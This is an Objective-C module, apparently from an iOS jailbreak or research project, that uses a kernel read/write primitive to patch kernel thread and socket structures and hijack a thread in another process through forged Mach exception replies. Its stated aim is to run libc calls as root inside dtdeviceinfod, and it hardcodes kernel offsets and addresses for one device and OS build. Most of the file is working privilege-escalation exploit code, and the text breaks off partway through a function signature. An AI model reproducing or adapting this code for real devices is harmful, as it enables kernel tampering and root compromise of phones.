// SPDX-License-Identifier: GPL-3.0-or-later
/*
 * RootAssist v4N (RA4_UID0_V4N) — Borrowed uid=0 RemoteCall module for Terminus
 * on iPhone14,7 (A15 / T8110) running iOS 27.0 (24A437).
 *
 * License & provenance: This module is adapted from the RemoteCall / TRO-dance /
 * guard-AST injection design of Zichao-xu/ADAM (GPL-3.0, commit 5594de0 / branch
 * air-27-amfi-probes-wip, file demo/app/remotecall/duo_milestone.m), which in turn
 * credits forcequit (RemoteCall), kolbicz/Cyanide-terminus, darksword TaskRop and
 * Terminus. Because it incorporates GPL-3.0 derived logic, THIS FILE is licensed
 * under the GNU General Public License v3.0 (see LICENSE in this directory),
 * independent of the top-level repository's MIT license for its own documents.
 *
 * Integration into Terminus (do not redistribute IPA binaries of others):
 *   1. Start from Terminus's clean remote_host.m; paste this file's contents
 *      before `static void ensure_lua_state(void)`.
 *   2. Register these three entries in the Lua C-function `fns` table:
 *      {"u4_ra4_status", l_u4_ra4_status},
 *      {"u4_ra4_run", l_u4_ra4_run},
 *      {"u4_ra4_verify_root_token", l_u4_ra4_verify_root_token}
 *   3. Build with xcodebuild -scheme Terminus -sdk iphoneos ARCHS=arm64e
 *      CODE_SIGNING_ALLOWED=NO and sign yourself for research on your own device.
 *
 * Safety invariants: unsafe_krw stays 0; soclose hard fuse on carrier socket
 * (usecount +0x100, retain=1) prevents sbflush reboot on process death; kernel
 * pointer span hard gate [0xffffffdc00000000, 0xfffffffc00000000); SPTM read-only
 * page blacklist (proc_ro, ucred); never targets pid<=1 / launchd; non-parked
 * timeout path performs zero writes to targetThread (prevents zone UAF tamper).
 */
// ============================================================================
// RootAssist v4 (RA4_UID0_V4) — Borrowed uid=0 via ADAM TRO-dance RemoteCall
// Hard-locked to iPhone14,7 (A15) / iOS 27.0 (24A437).
// Offline-verified against kernel 24A437 (input.macho, UUID DC15DBFE...) and ADAM duo_milestone.m.
//
// Safety architecture (all enforced in code):
//   1. gUnsafeKrwAllowed NEVER touched (strictly 0). Writes call socketCarrierWriteAtAddress
//      directly (exact 8B chunks with internal readback & rollback). No Lua kwrite, no unsafe_krw.
//   2. Socket carrier opened AT MOST ONCE per App process (latch).
//   3. soclose hard fuse applied IMMEDIATELY after carrier open, BEFORE any thread/RemoteCall work:
//        so+0x23c (usecount) and so+0x240 (retain) written in ONE 8B store:
//        usecount = origUC + 0x100 (>2), retain = 1.
//        Machine code at soclose (0xa75dce4): retain!=0 && old_usecount>2 -> decrement usecount,
//        socket_unlock (still >0, no soabort), return 0 WITHOUT touching sbflush.
//        If fuse fails -> abort before any TRO work and official-close carrier in @finally.
//   4. Built-in Stage A self-calibration on Terminus's OWN spin thread (full TRO dance + guard +
//      remote getpid() + original state restore + no-repeat verification). Stage B (dtdeviceinfod)
//      ONLY runs if Stage A passes 100% AND Stage A helper+wake threads both exited and joined.
//   5. D-58 thread discipline: NEVER pthread_join a helper unless gRA4HelperExited==1; NEVER
//      pthread_join a suspended-never-resumed thread (only pthread_cancel once, quarantine).
//   6. A15-specific non-fatal guard: machInfo = (7ULL<<32)|23 (type=7 -> EXC_GUARD delivery).
//      Writing type=0 panics this kernel ("guard_exc_info").
//   7. Pure libc remote calls only (getuid/geteuid/getpid/malloc/setjmp/open/write/close/chown/chmod).
//      NEVER posix_spawn untrusted binaries, NEVER touch launchd, NEVER write SPTM RO pages.
// ============================================================================

#import <mach/mach.h>
#import <mach/arm/thread_status.h>
#import <mach-o/dyld.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <fcntl.h>
#include <unistd.h>
#include <dlfcn.h>
#include <stdint.h>
#include <string.h>
#include <stdatomic.h>

@interface KRWContext (RA4Private)
- (BOOL)initializeA15CarrierProbeWithError:(NSError **)error;
- (BOOL)isStaged;
- (BOOL)supportsStableSocketCarrier;
- (BOOL)openStableSocketCarrierWithError:(NSError **)error;
- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout error:(NSError **)error;
- (void)markStableSocketCarrierANEStopped;
- (BOOL)isStableSocketCarrierActive;
- (BOOL)closeA15HostSessionWithError:(NSError **)error;
- (BOOL)hostFindProcByPID:(uint32_t)pid outWords:(uint64_t *)words error:(NSError **)error;
- (BOOL)socketCarrierReadAtAddress:(uint64_t)address output:(void *)output size:(size_t)size error:(NSError **)error;
- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address input:(const void *)input size:(size_t)size error:(NSError **)error;
- (BOOL)socketCarrierStoreChunkAtAddress:(uint64_t)address input:(const void *)input size:(size_t)size error:(NSError **)error;
@end

enum {
    RA4_PROC_RO_UCRED      = 0x30,
    RA4_UCRED_UID          = 0x18,
    RA4_PROC_PID           = 0x60,
    RA4_PROC_PCOMM         = 0x55c,
    RA4_TASK_THREADS       = 0x50,
    RA4_TASK_ITK_SPACE     = 0x310,
    RA4_TASK_EXC_GUARD     = 0x614,
    RA4_THREAD_CHAIN_NEXT  = 0x400,
    RA4_THREAD_CHAIN_PREV  = 0x408,
    RA4_THREAD_T_TRO       = 0x410,
    RA4_TRO_OWNER          = 0x0,
    RA4_TRO_TASK           = 0x28,
    RA4_TRO_EXC_ACTIONS    = 0x30,
    RA4_IPC_SPACE_TABLE    = 0x48,
    RA4_IPC_ENTRY_SIZE     = 0x18,
    RA4_IPC_PORT_KOBJ      = 0x50,
    RA4_THREAD_OPTIONS     = 0xc8,
    RA4_TH_IN_MACH_EXC     = 0x8000,
    RA4_THREAD_MACH_FLAGS  = 0x100,
    RA4_THREAD_KSTACKPTR   = 0x150,
    RA4_KSTACK_SAVED_FP    = 0x50,
    RA4_KSTACK_SAVED_LR    = 0x58,
    RA4_KSTACK_SAVED_SP    = 0x60,
    RA4_THREAD_CPU_DATA    = 0x1b8,
    RA4_CPU_ACTIVE_THREAD  = 0x30,
    RA4_CPU_PENDING_AST    = 0x4c,
    RA4_THREAD_MUTEX_DATA  = 0x438,
    RA4_THREAD_CTID        = 0x4e8,
    RA4_THREAD_AST         = 0x42c,
    RA4_AST_GUARD          = 0x1000,
    RA4_GUARD_OSREASON     = 0x3b0,
    RA4_GUARD_TYPE         = 0x3b4,
    RA4_GUARD_CODE         = 0x3b8,
    RA4_GUARD_SUBCODE      = 0x3c0,
    RA4_SO_USECOUNT        = 0x23c,
    RA4_SO_RETAIN          = 0x240,
    RA4_LOCK_NEEDS_WAKEUP  = 0x40000000U,
    RA4_INSTALL_MASK       = (0x1000 | (1u << EXC_BAD_ACCESS)), // EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS = 0x1002
    RA4_EXC_BEHAVIOR       = (EXCEPTION_STATE | MACH_EXCEPTION_CODES),
    RA4_FAKE_LR            = 0x401,
    RA4_USER_VA_MAX        = 0x7fffffffffULL,
};

typedef struct {
    uint64_t x[29];
    uint64_t fp, lr, sp, pc;
    uint32_t cpsr, flags;
} RA4ThreadState;

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint32_t flavor;
    uint32_t oldStateCount;
    RA4ThreadState state;
    uint64_t padding[2];
} RA4ExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCount;
    RA4ThreadState state;
} RA4ExceptionReply;

_Static_assert(sizeof(RA4ThreadState) == 0x110, "thread state size");
_Static_assert(offsetof(RA4ThreadState, lr) == 0xf0, "lr off");
_Static_assert(offsetof(RA4ThreadState, sp) == 0xf8, "sp off");
_Static_assert(offsetof(RA4ThreadState, pc) == 0x100, "pc off");
_Static_assert(offsetof(RA4ThreadState, flags) == 0x10c, "flags off");
_Static_assert(offsetof(RA4ExceptionMessage, state) == 0x40, "exc state off");
_Static_assert(sizeof(RA4ExceptionMessage) == 0x160, "exc msg size");
_Static_assert(sizeof(RA4ExceptionReply) == 0x13c, "exc reply size");

extern int pthread_create_suspended_np(pthread_t * __restrict, const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

// --- globals & latches -------------------------------------------------------
static BOOL gRA4OpenedOnce = NO;
static uint64_t gRA4ROPages[128];
static int gRA4ROCount = 0;

static _Atomic int gRA4HelperExited = 0;
static _Atomic int gRA4HelperResult = KERN_FAILURE;
static _Atomic int gRA4SpinStop = 0;
static _Atomic int gRA4SpinDone = 0;
static int gRA4FirstGuardMsOverride = 0;

enum {
    RA4WakeStarting = 0, RA4WakeReady = 1, RA4WakeRun = 2,
    RA4WakeDone = 3, RA4WakeCancel = 4, RA4WakeCancelled = 5
};
typedef struct {
    _Atomic int phase;
    _Atomic int result;
    _Atomic mach_port_t threadPort;
    mach_port_t dummyMach;
    mach_port_t exPort;
} RA4WakeContext;

// Static context so a quarantined thread never touches freed memory.
static RA4WakeContext gRA4WakeCtx;

static void RA4RegRO(uint64_t addr) {
    if (!addr || (addr >> 48) != 0xffffULL) return;
    uint64_t pg = addr & ~0x3fffULL;
    for (int i = 0; i < gRA4ROCount; ++i) if (gRA4ROPages[i] == pg) return;
    if (gRA4ROCount < 128) gRA4ROPages[gRA4ROCount++] = pg;
}
static BOOL RA4IsROPage(uint64_t addr) {
    uint64_t pg = addr & ~0x3fffULL;
    for (int i = 0; i < gRA4ROCount; ++i) if (gRA4ROPages[i] == pg) return YES;
    return NO;
}

static uint64_t RA4Canon(uint64_t raw) {
    const uint64_t mask = UINT64_C(0x7fffffffff);
    uint64_t v = raw & mask;
    return (v & UINT64_C(0x4000000000)) ? (v | ~mask) : v;
}
static BOOL RA4IsKptr(uint64_t v) {
    return v != 0 && (v >> 48) == 0xffffULL;
}
static BOOL RA4IsUserVA(uint64_t v) {
    return v != 0 && v <= RA4_USER_VA_MAX;
}
static uint64_t RA4DecodeSMR(uint64_t raw) {
    // Exact ADAM RCDecodeSMRPointer / kread_smrptr logic adapted to A15 39-bit canonical VA.
    const uint64_t sign = UINT64_C(0x4000000000);
    const uint64_t mask39 = UINT64_C(0x7fffffffff);
    uint64_t v = raw & mask39;
    if ((v & sign) == 0) {
        if (!v) return 0;
        v = (v & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        v &= ~UINT64_C(0x1f); // mandatory: strip low 5 SMR tag bits
    }
    return RA4Canon(v);
}

static BOOL RA4CarrierOK(void) {
    return sHostCtx && [sHostCtx isStableSocketCarrierActive] && !atomic_load(&gUnsafeKrwAllowed);
}

// copy_validate_kernel_addr (sub_A34D080) machine-code bounds:
// kernel span must lie inside [0xffffffdc00000000, 0xfffffffc00000000).
static BOOL RA4ValidKernelSpan(uint64_t addr, size_t len) {
    if (len == 0 || addr < UINT64_C(0xffffffdc00000000)) return NO;
    uint64_t end = addr + (uint64_t)len;
    if (end <= addr || end > UINT64_C(0xfffffffc00000000)) return NO;
    return (addr >> 48) == 0xffffULL;
}

static BOOL RA4ReadRaw(uint64_t addr, void *out, size_t len) {
    if (!RA4CarrierOK() || !out || len == 0 || len > 0x400) return NO;
    if (!RA4ValidKernelSpan(addr, len)) return NO;
    BOOL ok = NO;
    [gKrwLock lock];
    ok = [sHostCtx socketCarrierReadAtAddress:addr output:out size:len error:nil];
    [gKrwLock unlock];
    return ok;
}
static BOOL RA4ReadQ(uint64_t addr, uint64_t *out) {
    if ((addr & 7) != 0) return NO;
    uint64_t v = 0;
    if (!RA4ReadRaw(addr, &v, 8)) return NO;
    if (out) *out = v;
    return YES;
}
static BOOL RA4Read32(uint64_t addr, uint32_t *out) {
    if ((addr & 3) != 0) return NO;
    uint32_t v = 0;
    if (!RA4ReadRaw(addr, &v, 4)) return NO;
    if (out) *out = v;
    return YES;
}
static uint64_t RA4ReadPtr(uint64_t addr) {
    uint64_t v = 0;
    if (!RA4ReadQ(addr, &v)) return 0;
    return RA4Canon(v);
}
static uint32_t RA4Read32Val(uint64_t addr) {
    uint32_t v = 0;
    RA4Read32(addr, &v);
    return v;
}

// Exact write via socketCarrierWriteAtAddress (has built-in readback + rollback).
static BOOL RA4WriteRaw(uint64_t addr, const void *in, size_t len) {
    if (!RA4CarrierOK() || !in || len == 0 || len > 0x100) return NO;
    if (!RA4ValidKernelSpan(addr, len)) return NO;
    if (RA4IsROPage(addr)) return NO;
    uint64_t s = [sHostCtx slide];
    struct { uint64_t lo, hi; } ro[] = {
        { 0xfffffff007004000ULL + s, 0xfffffff0080f9000ULL + s },
        { 0xfffffff008140000ULL + s, 0xfffffff00ac74000ULL + s },
    };
    for (size_t i = 0; i < 2; ++i) {
        if (addr < ro[i].hi && addr + len - 1 >= ro[i].lo) return NO;
    }
    BOOL ok = NO;
    [gKrwLock lock];
    ok = [sHostCtx socketCarrierWriteAtAddress:addr input:in size:len error:nil];
    [gKrwLock unlock];
    return ok;
}
static BOOL RA4WriteQ(uint64_t addr, uint64_t val) {
    if ((addr & 7) != 0) return NO;
    return RA4WriteRaw(addr, &val, 8);
}
static BOOL RA4Write32(uint64_t addr, uint32_t val) {
    if ((addr & 3) != 0) return NO;
    return RA4WriteRaw(addr, &val, 4);
}

// Fuse single 8B store covering usecount (+0x23c low 32) and retain (+0x240 high 32).
static BOOL RA4WriteFusePair(uint64_t so, uint32_t uc, uint32_t ret) {
    if (!RA4ValidKernelSpan(so, 0x248) || (so & 7) != 0) return NO;
    uint64_t pair = ((uint64_t)ret << 32) | (uint64_t)uc;
    BOOL ok = NO;
    [gKrwLock lock];
    ok = [sHostCtx socketCarrierStoreChunkAtAddress:so + RA4_SO_USECOUNT input:&pair size:8 error:nil];
    [gKrwLock unlock];
    if (!ok) return NO;
    uint32_t uc2 = 0, rt2 = 0;
    if (!RA4Read32(so + RA4_SO_USECOUNT, &uc2) || !RA4Read32(so + RA4_SO_RETAIN, &rt2)) return NO;
    return uc2 == uc && rt2 == ret;
}

static BOOL RA4OpenCarrierOnceInProcess(NSString **logOut) {
    if (gRA4OpenedOnce) {
        if (logOut) *logOut = @"refused: carrier already opened once in this App process";
        return NO;
    }
    gRA4OpenedOnce = YES;
    [gKrwLock lock];
    RHEnsureInit();
    if (!sHostCtx) sHostCtx = [[KRWContext alloc] initWithLogger:^(NSString *line) { RHCtlLog(line); }];
    KRWContext *ctx = sHostCtx;
    Ivar iv = class_getInstanceVariable([KRWContext class], "_a15CarrierProbeMode");
    if (iv) *(BOOL *)((char *)(__bridge void *)ctx + ivar_getOffset(iv)) = YES;

    NSError *e1 = nil, *e2 = nil;
    BOOL ok1 = YES, ok2 = YES;
    if (!ctx.ready) {
        ok1 = [ctx initializeA15CarrierProbeWithError:&e1];
        if (ok1 && ctx.isStaged) ok2 = [ctx initializeA15CarrierProbeWithError:&e2];
    }
    if (!ok1 || !ok2 || !ctx.ready) {
        [ctx closeA15HostSessionWithError:nil];
        [gKrwLock unlock];
        if (logOut) *logOut = [NSString stringWithFormat:@"init failed ok1=%d ok2=%d err=%@", ok1, ok2, e1 ?: e2 ?: @""];
        return NO;
    }
    if (![ctx supportsStableSocketCarrier]) {
        [ctx closeA15HostSessionWithError:nil];
        [gKrwLock unlock];
        if (logOut) *logOut = @"supportsStableSocketCarrier=0";
        return NO;
    }
    NSError *oerr = nil;
    if (![ctx openStableSocketCarrierWithError:&oerr]) {
        [ctx closeA15HostSessionWithError:nil];
        [gKrwLock unlock];
        if (logOut) *logOut = [NSString stringWithFormat:@"openStableSocketCarrier failed: %@", oerr ?: @""];
        return NO;
    }
    NSError *qerr = nil;
    BOOL qok = [ctx quiesceTransportWithTimeout:15.0 error:&qerr];
    if (qok) [ctx markStableSocketCarrierANEStopped];
    BOOL active = qok && [ctx isStableSocketCarrierActive];
    if (!active) {
        [ctx closeA15HostSessionWithError:nil];
        [gKrwLock unlock];
        if (logOut) *logOut = @"post-open quiesce/active failed";
        return NO;
    }
    [gKrwLock unlock];
    return YES;
}

// Port -> kernel thread (with strict t_tro/owner self-verification).
static BOOL RA4ResolveThreadFromMachPort(uint64_t selfTask, mach_port_t name, uint64_t *thrOut, uint64_t *troOut) {
    if (!RA4IsKptr(selfTask) || !MACH_PORT_VALID(name)) return NO;
    uint64_t space = RA4ReadPtr(selfTask + RA4_TASK_ITK_SPACE);
    if (!RA4IsKptr(space)) return NO;
    uint64_t rawTable = 0;
    if (!RA4ReadQ(space + RA4_IPC_SPACE_TABLE, &rawTable)) return NO;
    uint64_t table = RA4DecodeSMR(rawTable);
    if (!RA4IsKptr(table)) return NO;
    uint64_t entry = table + ((uint64_t)name >> 8) * RA4_IPC_ENTRY_SIZE;
    uint64_t port = RA4ReadPtr(entry);
    if (!RA4IsKptr(port)) return NO;
    uint64_t thr = RA4ReadPtr(port + RA4_IPC_PORT_KOBJ);
    if (!RA4IsKptr(thr)) return NO;
    uint64_t tro = RA4ReadPtr(thr + RA4_THREAD_T_TRO);
    if (!RA4IsKptr(tro)) return NO;
    uint64_t owner = RA4ReadPtr(tro + RA4_TRO_OWNER);
    if (owner != thr) return NO;
    RA4RegRO(tro);
    if (thrOut) *thrOut = thr;
    if (troOut) *troOut = tro;
    return YES;
}

// --- threads: spin target, TRO helper, mutex wake -----------------------------
static void *RA4SpinMain(void *unused) {
    (void)unused;
    while (!atomic_load_explicit(&gRA4SpinStop, memory_order_acquire)) {
        (void)getpid();
        __asm__ volatile("yield" ::: "memory");
    }
    atomic_store_explicit(&gRA4SpinDone, 1, memory_order_release);
    return NULL;
}

static void RA4HelperExitTrampoline(void *rawResult) {
    atomic_store_explicit(&gRA4HelperResult, (int)(uintptr_t)rawResult, memory_order_relaxed);
    atomic_store_explicit(&gRA4HelperExited, 1, memory_order_release);
    pthread_exit(rawResult);
}

static void *RA4WakeMain(void *raw) {
    RA4WakeContext *c = (RA4WakeContext *)raw;
    atomic_store_explicit(&c->threadPort, mach_thread_self(), memory_order_relaxed);
    int expected = RA4WakeStarting;
    if (!atomic_compare_exchange_strong_explicit(&c->phase, &expected, RA4WakeReady,
                                                 memory_order_release, memory_order_acquire)) {
        atomic_store_explicit(&c->result, KERN_ABORTED, memory_order_relaxed);
        atomic_store_explicit(&c->phase, RA4WakeCancelled, memory_order_release);
        return NULL;
    }
    int ph = RA4WakeReady;
    while (ph == RA4WakeReady) {
        __asm__ volatile("yield" ::: "memory");
        ph = atomic_load_explicit(&c->phase, memory_order_acquire);
    }
    if (ph == RA4WakeRun) {
        kern_return_t kr = thread_set_exception_ports(c->dummyMach, 0, c->exPort,
            RA4_EXC_BEHAVIOR, ARM_THREAD_STATE64);
        atomic_store_explicit(&c->result, kr, memory_order_relaxed);
        atomic_store_explicit(&c->phase, RA4WakeDone, memory_order_release);
    } else {
        atomic_store_explicit(&c->result, KERN_ABORTED, memory_order_relaxed);
        atomic_store_explicit(&c->phase, RA4WakeCancelled, memory_order_release);
    }
    return NULL;
}

static BOOL RA4IssueWake(RA4WakeContext *c) {
    if (atomic_load_explicit(&c->phase, memory_order_acquire) != RA4WakeReady) return NO;
    atomic_store_explicit(&c->phase, RA4WakeRun, memory_order_release);
    for (unsigned i = 0; i < 600; ++i) {
        if (atomic_load_explicit(&c->phase, memory_order_acquire) == RA4WakeDone) break;
        usleep(10000);
    }
    return atomic_load_explicit(&c->phase, memory_order_acquire) == RA4WakeDone &&
           atomic_load_explicit(&c->result, memory_order_relaxed) == KERN_SUCCESS;
}

static BOOL RA4SetHelperThreadState(mach_port_t helperMach, uint64_t helperThread, RA4ThreadState *st) {
    uint64_t opts = 0;
    if (!RA4ReadQ(helperThread + RA4_THREAD_OPTIONS, &opts)) return NO;
    uint64_t marked = opts | RA4_TH_IN_MACH_EXC;
    if (!RA4WriteQ(helperThread + RA4_THREAD_OPTIONS, marked)) return NO;
    kern_return_t kr = thread_set_state(helperMach, ARM_THREAD_STATE64,
        (thread_state_t)st, ARM_THREAD_STATE64_COUNT);
    BOOL restored = RA4WriteQ(helperThread + RA4_THREAD_OPTIONS, opts);
    return (kr == KERN_SUCCESS) && restored;
}

// Find lck_mtx_lock_slow frame fp_slow on blocked helper kernel stack via fp chain.
// Triple machine-code signature: lr at fp+8 == 0xa1e25b4+slide, tro at fp-0x48 == dummyTro, mask at fp-0x38 == mask.
static uint64_t RA4FindTroSlot(uint64_t helperThread, uint64_t dummyTro, uint32_t masks, uint64_t slide, uint64_t *diagSP) {
    uint64_t K = RA4ReadPtr(helperThread + RA4_THREAD_KSTACKPTR);
    if (!RA4IsKptr(K)) return 0;
    uint64_t savedFP = RA4ReadPtr(K + RA4_KSTACK_SAVED_FP);
    uint64_t savedSP = RA4ReadPtr(K + RA4_KSTACK_SAVED_SP);
    if (diagSP) *diagSP = savedSP;
    if (!RA4IsKptr(savedFP) || !RA4IsKptr(savedSP)) return 0;
    uint64_t wantLR = 0xfffffff00a1e25b4ULL + slide;
    uint64_t prevFP = savedFP;
    uint64_t fp = savedFP;
    for (unsigned hop = 0; hop < 32 && RA4IsKptr(fp); ++hop) {
        if ((fp & 7) != 0) break;
        if (hop > 0 && fp <= prevFP) break;
        if (fp < savedSP || fp - savedSP > 0x10000ULL) break;
        uint64_t lrRaw = 0, prevRaw = 0;
        if (!RA4ReadQ(fp + 8, &lrRaw) || !RA4ReadQ(fp, &prevRaw)) break;
        if (RA4Canon(lrRaw) == wantLR) {
            uint64_t slot = fp - 0x48;
            uint64_t troVal = 0;
            uint32_t maskVal = 0;
            if (RA4ReadQ(slot, &troVal) && RA4Read32(slot + 0x10, &maskVal) &&
                RA4Canon(troVal) == dummyTro && maskVal == masks) {
                return slot;
            }
        }
        prevFP = fp;
        fp = RA4Canon(prevRaw);
    }
    return 0;
}

// --- exception messaging -----------------------------------------------------
static mach_port_t RA4CreateExceptionPort(void) {
    mach_port_options_t options;
    memset(&options, 0, sizeof(options));
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) return MACH_PORT_NULL;
    return port;
}

static kern_return_t RA4WaitException(mach_port_t port, RA4ExceptionMessage *msg, uint32_t timeoutMs) {
    memset(msg, 0, sizeof(*msg));
    mach_msg_option_t opt = MACH_RCV_MSG;
    if (timeoutMs != 0) opt |= MACH_RCV_TIMEOUT;
    return mach_msg(&msg->head, opt, 0, (mach_msg_size_t)sizeof(*msg), port,
                    timeoutMs == 0 ? MACH_MSG_TIMEOUT_NONE : (mach_msg_timeout_t)timeoutMs,
                    MACH_PORT_NULL);
}

static BOOL RA4ReplyException(RA4ExceptionMessage *m, RA4ThreadState *st) {
    RA4ExceptionReply reply;
    memset(&reply, 0, sizeof(reply));
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = (mach_msg_size_t)sizeof(reply);
    reply.head.msgh_remote_port = m->head.msgh_remote_port;
    reply.head.msgh_local_port = MACH_PORT_NULL;
    reply.head.msgh_id = m->head.msgh_id + 100;
    reply.ndr = m->ndr;
    reply.retCode = 0;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *st;
    kern_return_t kr = mach_msg((mach_msg_header_t *)&reply, MACH_SEND_MSG,
        (mach_msg_size_t)sizeof(reply), 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    return kr == KERN_SUCCESS;
}

// --- session state -----------------------------------------------------------
typedef struct {
    uint64_t targetThread, targetTask, targetTro;
    uint64_t origOptionsQ;
    mach_port_t exPort;
    RA4ExceptionMessage pending;
    BOOL havePending;
    RA4ThreadState originalState;
    BOOL haveOriginal;
} RA4Session;

static BOOL RA4ClearInMachException(RA4Session *s) {
    uint64_t cur = 0;
    if (!RA4ReadQ(s->targetThread + RA4_THREAD_OPTIONS, &cur)) return NO;
    uint64_t want = cur & ~(uint64_t)RA4_TH_IN_MACH_EXC;
    return RA4WriteQ(s->targetThread + RA4_THREAD_OPTIONS, want);
}

static BOOL RA4RemoteCall(RA4Session *s, uint64_t fn, const uint64_t *args, int nargs,
                          const uint64_t *data19, int ndata, uint32_t timeoutMs,
                          uint64_t *outRet, NSString **errOut) {
    if (!s->havePending) {
        if (errOut) *errOut = @"no pending exception for dispatch";
        return NO;
    }
    if (!fn || nargs < 0 || nargs > 8 || ndata < 0 || ndata > 10) {
        if (errOut) *errOut = @"bad remote call args";
        return NO;
    }
    RA4ThreadState st = s->pending.state;
    st.sp &= RA4_USER_VA_MAX; // strip PAC diversifier bits on sp for NO_PTRAUTH raw state
    st.fp &= RA4_USER_VA_MAX;
    st.pc = fn;
    st.lr = RA4_FAKE_LR;
    for (int i = 0; i < 8; ++i) st.x[i] = (i < nargs) ? args[i] : 0;
    for (int i = 0; i < ndata; ++i) st.x[19 + i] = data19[i];
    st.flags &= ~(uint32_t)(0x2 | 0x4 | 0x8); // clear IBSignedLR/KernelSignedPC/KernelSignedLR

    if (!RA4ClearInMachException(s)) {
        if (errOut) *errOut = @"clear TH_IN_MACH_EXCEPTION failed";
        return NO;
    }
    RA4ExceptionMessage held = s->pending;
    s->havePending = NO;
    if (!RA4ReplyException(&held, &st)) {
        if (errOut) *errOut = @"mach_msg exception reply send failed";
        return NO;
    }
    RA4ExceptionMessage next;
    kern_return_t kr = RA4WaitException(s->exPort, &next, timeoutMs);
    if (kr != KERN_SUCCESS) {
        if (errOut) *errOut = [NSString stringWithFormat:@"wait return trap timeout/err kr=0x%x", kr];
        return NO;
    }
    s->pending = next;
    s->havePending = YES;
    if (next.exception != EXC_BAD_ACCESS || next.codeCount < 2 || next.code[1] != RA4_FAKE_LR) {
        if (errOut) *errOut = [NSString stringWithFormat:@"unexpected fault exc=%u code1=0x%llx pc=0x%llx",
            next.exception, next.codeCount >= 2 ? next.code[1] : 0, next.state.pc];
        return NO;
    }
    if (outRet) *outRet = next.state.x[0];
    return YES;
}

static BOOL RA4WriteTargetViaSetjmp(RA4Session *s, uint64_t setjmpFn, uint64_t dst,
                                    const void *bytes, size_t length, uint32_t timeoutMs,
                                    NSString **errOut) {
    size_t padded = ((length + 79) / 80) * 80;
    uint8_t *tmp = (uint8_t *)calloc(1, padded + 64);
    if (!tmp) { if (errOut) *errOut = @"calloc setjmp tmp failed"; return NO; }
    if (bytes && length) memcpy(tmp, bytes, length);
    BOOL ok = YES;
    for (size_t off = 0; off < padded; off += 80) {
        uint64_t q[10];
        memcpy(q, tmp + off, sizeof(q));
        uint64_t args[8] = {dst + off, 0, 0, 0, 0, 0, 0, 0};
        uint64_t ret = 0;
        if (!RA4RemoteCall(s, setjmpFn, args, 1, q, 10, timeoutMs, &ret, errOut)) {
            ok = NO;
            break;
        }
    }
    free(tmp);
    return ok;
}

static uint64_t RA4TranslateFn(uint64_t localFn, uint32_t selfSlide, uint32_t targetSlide) {
    // dlsym returns PAC-signed function pointers on arm64e: strip PAC bits (ADAM kDuoUserVAMask).
    uint64_t canonical = localFn & RA4_USER_VA_MAX;
    if (!canonical || canonical < selfSlide) return 0;
    uint64_t translated = canonical - (uint64_t)selfSlide + (uint64_t)targetSlide;
    if (!translated || translated > RA4_USER_VA_MAX) return 0;
    return translated;
}

// Run one complete RemoteCall session on a target thread (self-contained, restores target).
// mode 0 = own-thread self-test getpid; mode 1 = dtdeviceinfod uid=0 root file proof.
static void RA4Step(NSMutableArray<NSString *> *arr, NSString *line) {
    if (arr && line) [arr addObject:line];
    if (line) {
        NSString *s = [NSString stringWithFormat:@"[RA4] %@\n", line];
        RHFileLog([s substringToIndex:s.length - 1]);
        @try {
            if (gLogFile) { fflush(gLogFile); fsync(fileno(gLogFile)); }
        } @catch (...) {}
    }
}

static void RA4LogTimeoutDiag(NSMutableArray<NSString *> *steps, uint64_t selfTask, mach_port_t exPort,
                              uint64_t targetThread, uint64_t targetTro, uint32_t origCtid) {
    uint32_t astNow = RA4Read32Val(targetThread + RA4_THREAD_AST);
    uint64_t miNow = 0; RA4ReadQ(targetThread + RA4_GUARD_OSREASON, &miNow);
    uint32_t ctidNow = RA4Read32Val(targetThread + RA4_THREAD_CTID);
    uint64_t arrNow = RA4ReadPtr(targetTro + RA4_TRO_EXC_ACTIONS);
    uint64_t p12 = 0, flBh = 0;
    if (RA4IsKptr(arrNow)) {
        uint64_t ea = arrNow + (uint64_t)EXC_GUARD * 0x20ULL;
        RA4ReadQ(ea, &p12);
        RA4ReadQ(ea + 8, &flBh);
    }
    // Resolve our exPort kernel ipc_port object for exact comparison
    uint64_t exPortObj = 0;
    if (selfTask && MACH_PORT_VALID(exPort)) {
        uint64_t space = RA4ReadPtr(selfTask + RA4_TASK_ITK_SPACE);
        uint64_t rawTbl = 0;
        if (RA4IsKptr(space) && RA4ReadQ(space + RA4_IPC_SPACE_TABLE, &rawTbl)) {
            uint64_t tbl = RA4DecodeSMR(rawTbl);
            if (RA4IsKptr(tbl)) exPortObj = RA4ReadPtr(tbl + ((uint64_t)exPort >> 8) * RA4_IPC_ENTRY_SIZE);
        }
    }
    uint64_t p12Canon = RA4Canon(p12);
    uint32_t fl12 = (uint32_t)(flBh & 0xffffffffULL);
    uint32_t bh12 = (uint32_t)(flBh >> 32);
    RA4Step(steps, [NSString stringWithFormat:@"DIAG astNow=0x%x miNow=0x%llx ctidNow=%u(orig=%u) p12Canon=0x%llx exPortObj=0x%llx match=%d fl=%u bh=0x%x",
        astNow, miNow, ctidNow, origCtid, p12Canon, exPortObj, (exPortObj && p12Canon == exPortObj) ? 1 : 0, fl12, bh12]);
}

static BOOL RA4RunOneSession(NSMutableDictionary *out, NSArray<NSString *> *prefixUnused,
                             NSString *tag, int mode, uint64_t selfTask, uint64_t selfThread,
                             uint64_t targetThread, uint64_t targetTask, uint64_t targetTro,
                             uint32_t targetPid, uint32_t selfSharedSlide, uint32_t targetSharedSlide,
